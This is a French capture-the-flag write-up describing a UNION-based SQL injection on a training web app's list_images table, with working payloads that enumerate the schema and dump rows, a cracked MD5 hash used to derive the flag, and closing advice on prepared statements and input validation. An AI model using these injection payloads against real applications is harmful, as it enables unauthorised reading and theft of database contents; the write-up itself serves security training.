# 11 - SQL Injection (UNION) via table `list_images`

## Description de la faille

Comme pour la faille SQL sur `member`, l’application utilise une valeur contrôlée par l’utilisateur dans une requête SQL **sans requêtes préparées** ni validation stricte.
Cela permet une **UNION-based SQL injection** pour lire le schéma de la base et exfiltrer le contenu d’une table.

Ici, l’énumération mène à la table `list_images`, dont une entrée contient une indication + un hash permettant d’obtenir le flag.

## Étapes de reproduction

### 1) Lister les tables de la base
```sql
1 UNION SELECT group_concat(table_name), NULL FROM information_schema.tables WHERE table_schema=database()
```
Résultat : `list_images`

### 2) Lister les colonnes de `list_images`
```sql
1 UNION SELECT column_name, NULL
FROM information_schema.columns
WHERE table_name=0x6c6973745f696d61676573
```
`0x6c6973745f696d61676573` = `list_images` (hex).

Colonnes :
`id, url, title, comment`

### 3) Extraire toutes les données
```sql
1 UNION SELECT CONCAT(id,0x7c,url,0x7c,title,0x7c,comment), NULL FROM list_images
```

On obtient notamment :
```
5|borntosec.ddns.net/images.png|Hack me ?|If you read this just use this md5 decode lowercase then sha256 to win this flag ! : 1928e8083cf461a51303633093573c46
```

### 4) Obtenir le flag à partir de l’indication
- MD5 : `1928e8083cf461a51303633093573c46` → `albatroz`
- Minuscules : `albatroz` (déjà en minuscules)
- SHA256 de `albatroz` → donne le flag.

## Bonus - Explications détaillé

Une **SQL injection** survient quand une application concatène des entrées utilisateur dans une requête SQL, permettant à un attaquant de modifier la requête exécutée.
La variante **UNION-based** permet d’ajouter un second `SELECT` et de faire afficher ses résultats dans la page, ce qui facilite l’exfiltration de données.

Pourquoi ça arrive :
- Paramètre `id` utilisé tel quel dans le SQL (pas de typage strict, pas d’échappement correct).
- Absence de **requêtes préparées** et de validation serveur.
- Messages d’erreur ou comportement permettant d’inférer la structure (nombre de colonnes, etc.).

Impact réel possible :
- Lecture/modification/suppression de données (selon les droits SQL).
- Vol d’identifiants, emails, hashes de mots de passe.

Pour s’en protéger :
- Utiliser des **requêtes préparées** (PDO avec bind, mysqli prepared, ORM, etc.).
- Valider et typer strictement les entrées (un id doit être un entier, refuser tout le reste).
- Compte SQL avec droits minimaux (pas de DROP/FILE/etc.).
- Ne pas exposer d’erreurs SQL, et monitorer les patterns d’injection (`UNION`, `information_schema`, etc.).